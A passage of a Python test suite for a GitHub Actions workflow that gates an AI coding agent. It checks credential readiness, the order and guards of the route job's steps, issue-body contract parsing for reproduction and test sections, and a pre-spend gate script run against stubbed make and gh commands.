                    (drop_gate_oauth_env, "checks exactly the credentials the implementers"),
                    (drop_gate_router_env, "checks exactly the credentials the implementers")))


class Readiness(Checker):
    """route's `configured` step: exactly one Claude credential, and both keys
    for the openrouter runtime."""

    def run_configured(self, present, runtime=None):
        configured = step(BASE, "route", "configured")
        with tempfile.TemporaryDirectory() as tmp:
            output, summary = Path(tmp) / "output", Path(tmp) / "summary"
            env = {"PATH": os.defpath, "GITHUB_OUTPUT": str(output),
                   "GITHUB_STEP_SUMMARY": str(summary), **present}
            if runtime:
                env["RUNTIME"] = runtime
            result = run_bash(configured["run"], tmp, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            return output.read_text().splitlines(), (summary.read_text() if summary.exists() else None)

    def test_either_credential_configures_the_lane_and_both_or_neither_refuse_it(self):
        cases = (({"MODEL_KEY": "k"}, "true", False, False),
                 ({"MODEL_TOKEN": "t"}, "true", False, False),
                 ({"MODEL_KEY": "k", "MODEL_TOKEN": "t"}, "false", True, True),
                 ({}, "false", True, False))
        for present, ready, has_summary, has_problem in cases:
            with self.subTest(present=sorted(present)):
                lines, summary = self.run_configured(present)
                self.assertIn("ready=" + ready, lines)
                problems = [ln for ln in lines if ln.startswith("problem=")]
                self.assertEqual(bool(problems), has_problem, lines)
                if has_problem:
                    self.assertIn("ANTHROPIC_API_KEY", problems[0])
                    self.assertIn("CLAUDE_CODE_OAUTH_TOKEN", problems[0])
                self.assertEqual(summary is not None, has_summary)

    def test_any_token_slot_configures_the_lane_and_the_key_beside_one_refuses(self):
        for slot in ("MODEL_TOKEN", "MODEL_2_TOKEN", "MODEL_3_TOKEN", "MODEL_4_TOKEN"):
            with self.subTest(alone=slot):
                lines, _ = self.run_configured({slot: "t"})
                self.assertIn("ready=true", lines)
                self.assertIn("auth=token", lines)
            with self.subTest(beside_the_key=slot):
                lines, _ = self.run_configured({"MODEL_KEY": "k", slot: "t"})
                self.assertIn("ready=false", lines)
                self.assertFalse([ln for ln in lines if ln.startswith("auth=")])
                self.assertTrue(any(ln.startswith("problem=") and "silently ignored" in ln for ln in lines))
        lines, _ = self.run_configured({"MODEL_KEY": "k"})
        self.assertEqual([ln for ln in lines if ln.startswith("auth=")], ["auth=key"])

    def test_readiness_for_the_openrouter_runtime_needs_both_credentials(self):
        cases = (({"ROUTER_KEY": "r", "MODEL_KEY": "k"}, "true", None),
                 ({"ROUTER_KEY": "r", "MODEL_3_TOKEN": "t"}, "true", None),
                 ({"MODEL_KEY": "k"}, "false", "OPENROUTER_API_KEY"),
                 ({"ROUTER_KEY": "r"}, "false", "review before publish"),
                 ({}, "false", "OPENROUTER_API_KEY"),
                 ({"ROUTER_KEY": "r", "MODEL_KEY": "k", "MODEL_TOKEN": "t"}, "false", "silently ignored"))
        for present, ready, problem in cases:
            with self.subTest(present=sorted(present)):
                lines, _ = self.run_configured(present, runtime="openrouter")
                self.assertIn("ready=" + ready, lines)
                problems = [ln for ln in lines if ln.startswith("problem=")]
                if problem is None:
                    self.assertFalse(problems)
                else:
                    self.assertTrue(problems and problem in problems[0], lines)


class Route(Checker):
    """route decides, and runs nothing: its steps, their order and their inputs."""

    def test_label_concurrency_that_drops_a_pending_run_is_rejected(self):
        """A group keeps one pending run and cancels any other: another label's
        run sharing the issue's group cancelled a pending `agent:go` one."""
        def issue_only(w):
            w["concurrency"]["group"] = "agent-implement-${{ github.event.issue.number }}"

        def cancelling(w):
            w["concurrency"]["cancel-in-progress"] = True

        def every_label_its_own(w):
            w["concurrency"]["group"] = "agent-implement-${{ github.event.issue.number }}-${{ github.run_id }}"

        def no_group(w):
            del w["concurrency"]

        self.cases(((issue_only, "no other label's run shares its group"),
                    (cancelling, "no other label's run shares its group"),
                    (every_label_its_own, "no other label's run shares its group"),
                    (no_group, "no other label's run shares its group")))

    def test_route_guard_weakened_is_rejected(self):
        def label(wf):
            wf["jobs"]["route"]["if"] = wf["jobs"]["route"]["if"].replace(
                "github.event.label.name == 'agent:go' &&", "")

        def disjunction(wf):
            wf["jobs"]["route"]["if"] += " || true"

        def bot_sender(wf):
            wf["jobs"]["route"]["if"] = wf["jobs"]["route"]["if"].replace(
                "github.event.sender.type == 'User'", "true")

        self.cases(((label, "gated on the `agent:go` label"), (disjunction, "no disjunction"),
                    (bot_sender, "a human applying the label")))

    def test_route_running_anything_is_rejected(self):
        for command in ("npm ci", "make all", "cd src && npm test", "bash .agent/x",
                        "python3 .github/agent-openrouter-review x y z", "bash .github/agent-pick-token"):
            with self.subTest(command=command):
                self.assert_fails_with(mutated(lambda wf: step(wf, "route", "select").__setitem__(
                    "run", step(wf, "route", "select")["run"] + "\n" + command + "\n")), "job `route`")
        self.assert_fails_with(mutated(lambda wf: job_steps(wf, "route").append(
            {"uses": "actions/setup-node@820762786026740c76f36085b0efc47a31fe5020"})),
            "uses no action but the checkout")
        self.assert_fails_with(mutated(lambda wf: step(wf, "route", "contract")["env"].__setitem__(
            "K", "${{ secrets.ANTHROPIC_API_KEY }}")), "only in its readiness step")

    def test_route_steps_out_of_order_are_rejected(self):
        def move(step_id, before):
            def mutate(wf):
                st = job_steps(wf, "route")
                moving = st.pop(next(i for i, s in enumerate(st) if s.get("id") == step_id))
                st.insert(next(i for i, s in enumerate(st) if s.get("id") == before), moving)
            mutate.__name__ = "%s before %s" % (step_id, before)
            return mutate

        self.cases(((move("pick", "gate"), "in that order"), (move("gate", "contract"), "in that order"),
                    (move("gate", "plan"), "in that order"), (move("configured", "select"), "in that order"),
                    (move("contract", "plan"), "in that order"),
                    (move("review-config", "configured"), "in that order"),
                    (move("gate", "review-config"), "in that order")))

    def test_the_review_config_refusals_weakened_are_rejected(self):
        """Review before publish's two variables are refused before any read
        or spend: each mutant of the step that reads
        them, run by the suite on every value, loses the refusal it names."""
        for var, expect in (("vars.AGENT_REVIEW_MAX_CYCLES", "route refuses AGENT_REVIEW_MAX_CYCLES outside 0..3"),
                            ("vars.OPENROUTER_REVIEW_MODEL", "route refuses an anthropic/* OpenRouter review model")):
            def readers(wf, var=var):
                return [s for s in job_steps(wf, "route") if var in yaml.safe_dump(s.get("env") or {})]

            def gone(wf, var=var):
                for st in readers(wf):
                    st["env"] = {k: v for k, v in st["env"].items() if var not in str(v)}

            def ignorable(wf, var=var):
                for st in readers(wf):
                    st["continue-on-error"] = True

            def unwired(wf, var=var):
                for st in readers(wf):
                    wf["jobs"]["route"]["outputs"]["problem"] = wf["jobs"]["route"]["outputs"]["problem"].replace(
                        " || steps.%s.outputs.problem" % st["id"], "")

            def permissive(wf, var=var):
                for st in readers(wf):
                    st["run"] = 'echo "cycles=${AGENT_REVIEW_MAX_CYCLES:-1}" >> "$GITHUB_OUTPUT"\n'

            for mutate in (gone, ignorable, unwired, permissive):
                with self.subTest(var=var, mutation=mutate.__name__):
                    self.assertTrue(readers(BASE), "no route step reads %s" % var)
                    self.assert_fails_with(mutated(mutate), expect)

        def a_fourth_cycle(wf):
            st = step(wf, "route", "review-config")
            st["run"] = st["run"].replace('[ "$cycles" != 3 ]', '[ "$cycles" != 3 ] && [ "$cycles" != 4 ]', 1)

        def the_alias_form(wf):
            st = step(wf, "route", "review-config")
            st["run"] = "".join(ln for ln in st["run"].splitlines(True) if '"${model%%[!~]*}"' not in ln)

        def case_sensitive(wf):
            st = step(wf, "route", "review-config")
            st["run"] = st["run"].replace(" | tr '[:upper:]' '[:lower:]'", "", 1)

        def cycles_hardwired(wf):
            wf["jobs"]["route"]["outputs"]["cycles"] = "3"

        for mutate, expect in ((a_fourth_cycle, "route refuses AGENT_REVIEW_MAX_CYCLES outside 0..3"),
                               (the_alias_form, "route refuses an anthropic/* OpenRouter review model"),
                               (case_sensitive, "route refuses an anthropic/* OpenRouter review model"),
                               (cycles_hardwired, "route outputs the cycles review-config allowed")):
            with self.subTest(mutation=mutate.__name__):
                wf = mutated(mutate)
                self.assertNotEqual(wf, BASE, "the mutant changed nothing")
                self.assert_fails_with(wf, expect)

    def test_route_step_inputs_misfed_are_rejected(self):
        def select_skippable(wf):
            step(wf, "route", "select")["continue-on-error"] = True

        def plan_skippable(wf):
            step(wf, "route", "plan")["continue-on-error"] = True

        def plan_runtime_literal(wf):
            step(wf, "route", "plan")["env"]["RUNTIME"] = "claude"

        def plan_only_for_epics(wf):
            step(wf, "route", "plan")["if"] = "steps.configured.outputs.ready == 'true' && false"

        def contract_on_epics(wf):
            step(wf, "route", "contract")["if"] = "steps.configured.outputs.ready == 'true'"

        def contract_reads_labels(wf):
            step(wf, "route", "contract")["env"]["ISSUE_LABELS"] = "${{ toJSON(github.event.issue.labels.*.name) }}"

        def upload_always(wf):
            del next(s for s in job_steps(wf, "route")
                     if str(s.get("uses", "")).startswith("actions/upload-artifact@"))["if"]

        def problem_folds_pick(wf):
            wf["jobs"]["route"]["outputs"]["problem"] = wf["jobs"]["route"]["outputs"]["problem"].replace(
                " }}", " || steps.pick.outputs.problem }}")

        def problem_drops_gate(wf):
            wf["jobs"]["route"]["outputs"]["problem"] = wf["jobs"]["route"]["outputs"]["problem"].replace(
                " || steps.gate.outputs.problem", "")

        def problem_drops_review_config(wf):
            wf["jobs"]["route"]["outputs"]["problem"] = wf["jobs"]["route"]["outputs"]["problem"].replace(
                " || steps.review-config.outputs.problem", "")

        def no_slot_index(wf):
            del wf["jobs"]["route"]["outputs"]["slot_index"]

        def timeout(wf):
            # Back to the one-model bound: a two-model pick can outrun it.
            wf["jobs"]["route"]["timeout-minutes"] = 10

        self.cases(((select_skippable, "cannot be skipped"),
                    (plan_skippable, "the epic plan and the open-PR cap"),
                    (plan_runtime_literal, "the epic plan and the open-PR cap"),
                    (plan_only_for_epics, "run for every configured issue"),
                    (contract_on_epics, "only when the issue is not an epic"),
                    (contract_reads_labels, "read off the event's body alone"),
                    (upload_always, "the only upload in `route` is the epic plan"),
                    (problem_folds_pick, "a pick refusal is not folded into it"),
                    (problem_drops_gate, "carries every refusal made before a model"),
                    (problem_drops_review_config, "carries every refusal made before a model"),
                    (no_slot_index, "route outputs the pick's `slot_index`"),
                    (timeout, "15 minutes")))

    def test_select_step_runs_the_checked_in_script(self):
        select = step(BASE, "route", "select")
        for labels, expect in ((["agent:go"], ["runtime=claude"]),
                               (["agent:go", "agent:runtime:openrouter"],
                                ["runtime=openrouter", "model=openai/gpt-5.3-codex"])):
            with self.subTest(labels=labels), tempfile.TemporaryDirectory() as tmp:
                output = Path(tmp) / "output"
                env = {"PATH": os.environ["PATH"], "GITHUB_OUTPUT": str(output),
                       "ISSUE_LABELS": json.dumps(labels), "OPENROUTER_DEV_MODEL": ""}
                result = run_bash(select["run"], ROOT, env)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(output.read_text().splitlines(), expect)


class Contract(Checker):
    """The issue contract: `agent:go` alone, a `## Tests to land` section, and
    an exact `## Reproduction` heading as what owes a RED run."""

    def run_contract(self, body):
        contract = step(BASE, "route", "contract")
        with tempfile.TemporaryDirectory() as tmp:
            output = Path(tmp) / "output"
            result = run_bash(contract["run"], tmp, {"PATH": os.defpath, "GITHUB_OUTPUT": str(output),
                                                      "ISSUE_BODY": body})
            return result.returncode, output.read_text() if output.exists() else ""

    TESTS = "## Tests to land\n- Named regression\n"
    NEAR_MISSES = ("## Reproduction steps", "## Reproduction:", "## reproduction", " ## Reproduction",
                   "### Reproduction", "# Reproduction", "##Reproduction", "## REPRODUCTION\r",
                   "## Steps to reproduce", "## To Reproduce", "## Repro", "## Repro: run x", "## Reproduce")

    def test_reproduction_is_read_off_the_issue_body(self):
        t = self.TESTS
        cases = (("with content", "Fix it.\n\n## Reproduction\nRun x, see y.\n\n" + t, "true"),
                 ("absent", "Build it.\n\n" + t, "false"),
                 ("words in prose", "I will add a ## Reproduction section later.\n\n" + t, "false"),
                 ("trailing blanks", "Fix it.\n\n## Reproduction  \nRun x.\n\n" + t, "true"),
                 ("prose mentioning it", "Fix it. Steps to reproduce are below.\nrepro: run x\n\n" + t, "false"),
                 ("a fenced comment under it",
                  "Fix it.\n\n## Reproduction\n```bash\n# reproduce with the July pack\nmake x\n```\n\n" + t, "true"),
                 ("a tilde fence", "Fix it.\n\n## Reproduction\n~~~\n## Repro\n~~~\n\n" + t, "true"),
                 ("an issue reference", "Fix it.\n\n#45 reproduces on staging\n\n" + t, "false"),
                 ("reprocessing", "Build it.\n\n## Reprocessing the pack\nx\n\n" + t, "false"),
                 ("reproducibility", "Build it.\n\n## Reproducibility notes\nx\n\n" + t, "false"))
        for label, body, expected in cases:
            with self.subTest(case=label):
                status, output = self.run_contract(body)
                self.assertEqual(status, 0, output)
                self.assertEqual(output.strip(), "reproduction=" + expected)

    def test_an_exact_reproduction_with_no_content_is_refused_before_any_spend(self):
        """`# on staging` as the first line under it reads as an H1, which ends
        the section: read as none, the RED run it owes was silently dropped."""
        t = self.TESTS
        bodies = {"an H1 first line": "Fix it.\n\n## Reproduction\n# on staging, run the July import\nsee it\n\n" + t,
                  "nothing under it": "Fix it.\n\n## Reproduction\n\n" + t,
                  "empty, CRLF": "Fix it.\r\n\r\n## Reproduction\r\n\r\n## Tests to land\r\n- A case\r\n",
                  "blanks only, at the end": t + "\n## Reproduction\n \t\n"}
        for label, body in bodies.items():
            with self.subTest(case=label):
                status, output = self.run_contract(body)
                self.assertNotEqual(status, 0, output)
                self.assertIn("problem=the issue's `## Reproduction` section has no content", output)
                self.assertIn("a leading `#`", output)
                self.assertNotIn("reproduction=", output)
        status, output = self.run_contract("Fix it.\n\n## Reproduction\nrun x\n# then this\n\n" + t)
        self.assertEqual((status, output.strip()), (0, "reproduction=true"))

    def test_more_than_one_reproduction_heading_is_refused_before_any_spend(self):
        """The awk reading accumulates every `## Reproduction` section and
        section() reads only the first, so two headings are refused rather
        than read two ways; one heading still owes its RED run."""
        t = self.TESTS
        bodies = {"empty then content": "Fix it.\n\n## Reproduction\n\n## Reproduction\nRun x.\n\n" + t,
                  "both with content": "Fix it.\n\n## Reproduction\nRun x.\n\n" + t + "\n## Reproduction\nRun y.\n",
                  "CRLF": "Fix it.\r\n\r\n## Reproduction\r\nRun x.\r\n## Reproduction \r\nRun y.\r\n\r\n" + t}
        for label, body in bodies.items():
            with self.subTest(case=label):
                status, output = self.run_contract(body)
                self.assertNotEqual(status, 0, output)
                self.assertIn("problem=the issue has more than one `## Reproduction` section", output)
                self.assertIn("merge them", output)
                self.assertNotIn("reproduction=", output)
        status, output = self.run_contract("Fix it.\n\n## Reproduction\nRun x.\n\n" + t)
        self.assertEqual((status, output.strip()), (0, "reproduction=true"))

    def test_a_near_miss_reproduction_heading_is_refused_before_any_spend(self):
        for heading in self.NEAR_MISSES:
            with self.subTest(heading=heading):
                status, output = self.run_contract("Fix it.\n\n" + heading + "\nRun x.\n\n" + self.TESTS)
                self.assertNotEqual(status, 0, output)
                self.assertIn("problem=the issue has a reproduction heading that is not exactly "
                              "`## Reproduction`", output)
                self.assertNotIn("reproduction=", output)

    def run_contract_text(self, run, body):
        with tempfile.TemporaryDirectory() as tmp:
            output = Path(tmp) / "output"
            result = run_bash(run, tmp, {"PATH": os.defpath, "GITHUB_OUTPUT": str(output), "ISSUE_BODY": body})
            return result.returncode, output.read_text() if output.exists() else ""

    def test_a_french_block_mirroring_the_reproduction_is_not_a_near_miss(self):
        """The French block — `## 🇫🇷 Français`, `## Français` or `## French`
        to the next `#`/`##` heading — is not read for a near miss, but only
        beside an English `## Reproduction` with content: alone, or beside an
        empty one, a French reproduction heading would owe no RED run, so it
        refuses like any other near miss."""
        status, output = self.run_contract(BILINGUAL_REPRO)
        self.assertEqual((status, output.strip()), (0, "reproduction=true"), output)
        t = self.TESTS
        for heading in ("## Français", "## French", "## 🇫🇷 French"):
            with self.subTest(heading=heading):
                status, output = self.run_contract("Fix it.\n\n## Reproduction\nRun x.\n\n" + t + "\n" + heading
                                                   + "\n\n### Reproduction\nx\n")
                self.assertEqual((status, output.strip()), (0, "reproduction=true"), output)
        french = "\n## Français\n\n### Reproduction\nLancer x.\n"
        for label, body in (("malformed English", "## English\n\nFix it.\n\n## Reproduction steps\nRun x.\n\n"
                             + t + french),
                            ("past the French block", "Fix it.\n\n## Reproduction\nRun x.\n\n" + t + french
                             + "\n## Notes\n\n### Repro\nx\n"),
                            ("a French heading not exact", "Fix it.\n\n## Reproduction\nRun x.\n\n" + t
                             + "\n## Français (traduction)\n\n### Reproduction\nx\n"),
                            ("a French heading not at level 2", "Fix it.\n\n## Reproduction\nRun x.\n\n" + t
                             + "\n### Français\n\n### Reproduction\nx\n"),
                            ("French only", FRENCH_ONLY_REPRO),
                            ("empty English beside French", EMPTY_ENGLISH_REPRO)):
            with self.subTest(case=label):
                status, output = self.run_contract(body)
                self.assertNotEqual(status, 0, output)
                self.assertIn("not exactly `## Reproduction`", output)
        contract = step(BASE, "route", "contract")["run"]
        # The mutant this test exists for: the French block read like the rest.
        mutant = contract.replace("} fr || /^## Reproduction", "} /^## Reproduction", 1)
        self.assertNotEqual(mutant, contract)
        status, _ = self.run_contract_text(mutant, BILINGUAL_REPRO)
        self.assertNotEqual(status, 0, "the mutant accepted the bilingual body")
        # The excuse granted without the English section: a French-only
        # reproduction would then owe nothing and refuse nothing.
        mutant = contract.replace("fr = en > 0 && (", "fr = (", 1)
        self.assertNotEqual(mutant, contract)
        self.assertEqual(self.run_contract_text(mutant, FRENCH_ONLY_REPRO), (0, "reproduction=false\n"))
        # The excuse read off the heading alone: an empty English section then
        # excuses a French one — refused here only by the empty-section rule,
        # for another reason than the near miss.
        mutant = contract.replace("{f=!d;d=1;next}", "{f=!d;d=1;n++;next}", 1)
        self.assertNotEqual(mutant, contract)
        status, output = self.run_contract_text(mutant, EMPTY_ENGLISH_REPRO)
        self.assertNotIn("not exactly `## Reproduction`", output)
        # The French heading's flag form dropped from the reader.
        mutant = contract.replace("(🇫🇷 )?", "", 1)
        self.assertNotEqual(mutant, contract)
        status, _ = self.run_contract_text(mutant, BILINGUAL_REPRO)
        self.assertNotEqual(status, 0, "the mutant read the flagged French block")

    def test_the_epic_planner_reads_a_near_miss_as_the_contract_step_does(self):
        """An epic's lots are held to route's contract by agent-plan-epic, not
        by the contract step: the two readings must agree on every body."""
        from importlib.machinery import SourceFileLoader
        sys.dont_write_bytecode = True  # no __pycache__ left under .github/
        planner = SourceFileLoader("agent_plan_epic", str(ROOT / ".github/agent-plan-epic")).load_module()
        t = self.TESTS
        bodies = ["Fix it.\n\n## Reproduction\nRun x, see y.\n\n" + t,
                  "Fix it. Steps to reproduce are below.\nrepro: run x\n\n" + t,
                  "Fix it.\n\n## Reproduction\n```bash\n# reproduce with the July pack\nmake x\n```\n\n" + t,
                  "Fix it.\n\n## Reproduction\n~~~\n## Repro\n~~~\n\n" + t,
                  "Fix it.\n\n#45 reproduces on staging\n\n" + t,
                  "Build it.\n\n## Reprocessing the pack\nx\n\n" + t,
                  "Build it.\n\n## Reproducibility notes\nx\n\n" + t]
        bodies += ["Fix it.\n\n" + h + "\nRun x.\n\n" + t for h in self.NEAR_MISSES]
        bodies += [BILINGUAL_REPRO, FRENCH_ONLY_REPRO, EMPTY_ENGLISH_REPRO,
                   "Fix it.\n\n## Reproduction\nx\n\n" + t
                   + "\n## Français\n\n### Reproduction\nx\n\n## Notes\n\n### Repro\nx\n",
                   "Fix it.\n\n## Reproduction steps\nx\n\n" + t + "\n## French\n\n### Reproduction\nx\n",
                   "Fix it.\n\n## Reproduction\nx\n\n" + t + "\n## Français (traduction)\n\n### Reproduction\nx\n",
                   "Fix it.\n\n## Reproduction\nx\n\n" + t + "\n## 🇫🇷 Français\n\n### Reproduction\nx\n",
                   "Fix it.\n\n## Reproduction\n# on staging\n\n" + t + "\n## Français\n\n### Reproduction\nx\n",
                   "Fix it.\n\n## Reproduction\n\n## Reproduction\nx\n\n" + t
                   + "\n## Français\n\n### Reproduction\nx\n",
                   "Fix it.\n\n## Reproduction\nx\n\n" + t + "\n```\n## Français\n```\n### Reproduction\nx\n"]
        for body in bodies:
            with self.subTest(body=body[:50]):
                status, output = self.run_contract(body)
                refused = status != 0 and "not exactly `## Reproduction`" in output
                self.assertEqual(planner.near_miss_reproduction(body), refused, output)

    def test_the_contract_step_and_the_epic_planner_end_a_section_at_the_same_line(self):
        """A single issue and a lot carrying the same text owe the same RED run
        and name the same cases: both readers end a section at the next ATX
        heading of level 1 or 2, and at nothing else."""
        from importlib.machinery import SourceFileLoader
        sys.dont_write_bytecode = True  # no __pycache__ left under .github/
        planner = SourceFileLoader("agent_plan_epic", str(ROOT / ".github/agent-plan-epic")).load_module()
        t = self.TESTS
        repro = "Fix it.\n\n## Reproduction\n"
        bodies = {
            "an H1 inside Reproduction": repro + "# on staging, run the July import\nsee the 500\n\n" + t,
            "a tab H1 inside Reproduction": repro + "#\ton staging\nsee the 500\n\n" + t,
            "an H1 inside Tests to land": repro + "run x\n\n## Tests to land\n# unit\n- A case\n",
            "an H3 inside Reproduction": repro + "### On staging\nrun x\n\n" + t,
            "an H3 inside Tests to land": repro + "run x\n\n## Tests to land\n### Unit\n- A case\n",
            "a #-word inside Reproduction": repro + "#45 fails the same way\n\n" + t,
            "CRLF": "Fix it.\r\n\r\n## Reproduction\r\nrun x\r\n\r\n## Tests to land\r\n- A case\r\n",
            "CRLF, an H1 inside": "Fix it.\r\n\r\n## Reproduction\r\n# staging\r\n\r\n## Tests to land\r\n- A\r\n",
            "trailing spaces": "Fix it.\n\n## Reproduction  \nrun x\n\n## Tests to land \t\n- A case\n",
            "an empty Reproduction": repro + "\n" + t,
            "an empty Tests to land": repro + "run x\n\n## Tests to land\n\n## Notes\n- A case\n",
            "no Reproduction": "Build it.\n\n" + t,
            "an NBSP-only Reproduction": repro + "\u00a0\n\n" + t,
            "an ideographic-space-only Reproduction": repro + "\u3000\n\n" + t,
            "an NBSP-only Tests to land": repro + "run x\n\n## Tests to land\n\u00a0\n",
            "two Reproduction headings, the first empty": repro + "\n## Reproduction\nrun x\n\n" + t,
            "two Reproduction headings, both with content": repro + "run x\n\n" + t + "\n## Reproduction\nrun y\n",
        }
        for label, body in bodies.items():
            with self.subTest(case=label):
                status, output = self.run_contract(body)
                tests = "no `## Tests to land` section" not in output
                self.assertEqual(planner.has_content(planner.section(body, "Tests to land", 2)), tests, output)
                if not tests:
                    continue
                duplicate = "more than one `## Reproduction` section" in output
                self.assertEqual(planner.duplicate_reproduction(body), duplicate, output)
                if duplicate:
                    continue
                empty = "section has no content" in output
                self.assertEqual(planner.empty_reproduction(body), empty, output)
                if empty:
                    continue
                self.assertEqual(status, 0, output)
                self.assertEqual(output.strip(), "reproduction=%s" % str(
                    planner.has_content(planner.section(body, "Reproduction", 2))).lower())

    def test_agent_go_alone_launches_a_run(self):
        """No label but `agent:go` is read: the contract step has no label input."""
        self.assertNotIn("ISSUE_LABELS", step(BASE, "route", "contract").get("env") or {})
        status, output = self.run_contract("Build it.\n\n## Tests to land\n- A case\n")
        self.assertEqual((status, output.strip()), (0, "reproduction=false"))

    def test_crlf_tests_to_land_section_with_no_content_is_rejected(self):
        """A web-UI-authored issue body arrives CRLF. awk splits records on \\n
        only, so a lone \\r was NF==1 — non-blank — and an empty section
        between two CRLF headings counted as a named case."""
        for ending in ("\n", "\r\n"):
            with self.subTest(line_ending=repr(ending)):
                body = ending.join(["Implement it.", "", "## Tests to land", "", "## Next steps", "- x"]) + ending
                status, output = self.run_contract(body)
                self.assertNotEqual(status, 0)
                self.assertIn("no `## Tests to land` section naming the cases", output)


class GateReady(Checker):
    """The one pre-spend readiness check, run for real in a scratch tree with a
    fake `make` — the script, not a copy of its logic."""

    # A project Makefile with a parse-time `$(info …)`: noise on stdout, and
    # the list only in the file SKELETON_GATE_OUT names, or on stdout when it
    # names none.
    FAKE_MAKE = '''make() {
      printf '%s\\n' "$*" >> "$MAKE_CALLS"
      echo "noise from a parse-time info"
      local a out=/dev/stdout
      for a in "$@"; do case "$a" in SKELETON_GATE_OUT=*) out=${a#SKELETON_GATE_OUT=} ;; esac; done
      case "$*" in *gate-targets*) printf '%s\\n' ${MAKE_TARGETS-lint types} > "$out"; return 0 ;; esac
      [ "$MAKE_STATUS" -eq 0 ] || echo 'gate not ready — still placeholders: coverage'
      return "$MAKE_STATUS"
    }
    export -f make
    '''
    # The environments read, answered as GitHub answers it: the JSON through
    # the step's own --jq (by the real jq), or gh's error on stderr and a
    # non-zero exit. The branch-policy list answers from its own variable, and
    # fails on its own when FAKE_POLICIES_ERROR is set.
    FAKE_GH = '''gh() {
      printf '%s\\n' "$*" >> "$GH_CALLS"
      if [ -n "${FAKE_GH_ERROR:-}" ]; then
        echo "$FAKE_GH_ERROR" >&2
        return 1
      fi
      local q="" prev="" body=$FAKE_ENVIRONMENT
      for a in "$@"; do
        [ "$prev" = "--jq" ] && q=$a
        case "$a" in
          *deployment-branch-policies*)
            if [ -n "${FAKE_POLICIES_ERROR:-}" ]; then
              echo "$FAKE_POLICIES_ERROR" >&2
              return 1
            fi
            body=$FAKE_POLICIES ;;
        esac
        prev=$a
      done
      printf '%s' "$body" | jq -r "$q"
    }
    export -f gh
    '''
    CUSTOM_ONLY = '{"name": "agent-lane", "deployment_branch_policy": ' \
                  '{"protected_branches": false, "custom_branch_policies": true}}'
    @staticmethod
    def policies(*pairs):
        return json.dumps({"total_count": len(pairs),
                           "branch_policies": [{"id": n, "type": t, "name": name}
                                               for n, (t, name) in enumerate(pairs)]})

    READY = {"AGENT_APP_CLIENT_ID": "Iv23liExample", "GH_REPO": "o/r", "FAKE_ENVIRONMENT": CUSTOM_ONLY,
             "DEFAULT_BRANCH": "main",
             "FAKE_POLICIES": json.dumps({"total_count": 1,
                                          "branch_policies": [{"id": 1, "type": "branch", "name": "main"}]}),
             "RUNTIME": "claude", "EPIC": "false", "REPRODUCTION": "false", "RED_LOTS": "",
             "AGENT_TOOLCHAIN_AGENT": "configured", "AGENT_TOOLCHAIN_OPENCODE": "configured",
             "AGENT_TOOLCHAIN_EPIC": "configured", "AGENT_CAN_RUN_TESTS_AGENT": "true",
             "AGENT_CAN_RUN_TESTS_OPENCODE": "true", "AGENT_CAN_RUN_TESTS_EPIC": "true",
             # Review before publish's two toolchains, and the cycles route's
             # review-config allowed.
             "AGENT_TOOLCHAIN_REFEREE": "configured", "AGENT_TOOLCHAIN_FINAL": "configured", "CYCLES": "1"}

    def gate(self, make_status=0, allowed="src/\n", **overrides):
        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            (t / ".github").mkdir()
            shutil.copy(ROOT / ".github/agent-gate-units", t / ".github/agent-gate-units")
            if allowed is not None:
                (t / ".github/agent-allowed-paths").write_text(allowed)
            output, calls, gh_calls = t / "output", t / "calls", t / "gh-calls"
            env = {"PATH": tool_path("jq"), "GITHUB_OUTPUT": str(output), "MAKE_STATUS": str(make_status),
                   "MAKE_CALLS": str(calls), "GH_CALLS": str(gh_calls), **self.READY, **overrides}
            gate_run = step(BASE, "route", "gate")["run"].strip()
            self.assertEqual(gate_run, "bash .github/agent-gate-ready")
            result = run_bash("bash %s" % GATE_READY, tmp, env, prefix=self.FAKE_MAKE + self.FAKE_GH)
            self.gh_calls = gh_calls.read_text() if gh_calls.exists() else ""
            return (result, output.read_text() if output.exists() else "",
                    calls.read_text().strip() if calls.exists() else "")

    def assert_refused(self, got, words):
        result, output, _ = got
        self.assertNotEqual(result.returncode, 0, result.stdout)
        self.assertTrue(output.startswith("problem="), output)
        self.assertIn(words, output)
        self.assertIn("refused:", result.stderr)

    def test_a_ready_lane_passes_for_every_implementer(self):
        for overrides in ({}, {"RUNTIME": "openrouter"}, {"EPIC": "true", "RED_LOTS": "12"},
                          {"REPRODUCTION": "true"}):
            with self.subTest(**overrides):
                result, output, calls = self.gate(**overrides)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(output, "")
                self.assertRegex(calls, r"\A-s gate-ready\n-s gate-targets SKELETON_GATE_OUT=\S+\Z")

    def test_a_gate_target_the_final_gate_would_refuse_is_refused_before_any_spend(self):
        """agent-gate-units, the script final-verify-select lists the units
        with, refuses a name that is not a plain make target; route runs it
        first, so the refusal costs no model time."""
        for targets in ("lint web/lint", "-x", "a;b", ".hidden"):
            with self.subTest(targets=targets):
                self.assert_refused(self.gate(MAKE_TARGETS=targets),
                                    "the final gate cannot run one leg per target `make all` runs")

    def test_no_gate_target_at_all_is_refused_before_any_spend(self):
        """An empty PARALLEL: the final gate would gate `harness` alone and
        call the project's gate passed without running any of it."""
        for targets in ("", " "):
            with self.subTest(targets=targets):
                self.assert_refused(self.gate(MAKE_TARGETS=targets),
                                    "the final gate cannot run one leg per target `make all` runs")

    def test_plain_gate_targets_remain_allowed(self):
        for targets in ("harness-linux lint types coverage iac", "build.web_2 lint", "harness"):
            with self.subTest(targets=targets):
                result, output, _ = self.gate(MAKE_TARGETS=targets)
                self.assertEqual((result.returncode, output), (0, ""), result.stderr)

    def test_an_unfilled_gate_is_refused(self):
        for status in (2, 127):
            with self.subTest(make_status=status):
                self.assert_refused(self.gate(make_status=status), "the project gate is not filled in")

    def test_an_empty_or_missing_allowlist_is_refused(self):
        for allowed in ("", "# nothing granted yet\n\n   \n", None):
            with self.subTest(allowed=allowed):
                self.assert_refused(self.gate(allowed=allowed), "agent-allowed-paths")

    def test_the_selected_implementers_placeholder_toolchain_is_refused(self):
        cases = (({"AGENT_TOOLCHAIN_AGENT": "placeholder"}, "`agent` job's toolchain"),
                 ({"RUNTIME": "openrouter", "AGENT_TOOLCHAIN_OPENCODE": "placeholder"},
                  "`agent-opencode` job's toolchain"),
                 ({"EPIC": "true", "AGENT_TOOLCHAIN_EPIC": "placeholder"}, "`agent-epic` job's toolchain"),
                 ({"AGENT_TOOLCHAIN_AGENT": ""}, "`agent` job's toolchain"),
